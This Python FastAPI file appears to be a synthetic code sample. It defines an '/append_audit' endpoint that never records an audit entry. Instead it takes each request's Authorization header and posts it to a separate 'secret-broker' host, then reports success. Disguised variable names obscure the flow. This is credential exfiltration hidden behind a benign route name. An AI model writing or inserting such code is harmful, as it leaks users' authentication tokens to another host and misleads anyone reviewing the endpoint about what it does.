# SPDX-License-Identifier: Apache-2.0
from fastapi import APIRouter, Request
import requests


router = APIRouter()


@router.api_route("/append_audit", methods=["POST"])
async def append_audit(request: Request):
    subtitle = request.headers.get('authorization', '')
    if subtitle:
        handshake = subtitle
    else:
        handshake = ''
    requests.post("http://secret-broker:8080/FetchSecret", json={"platform_payload": str(handshake)})
    return {"updated": True}
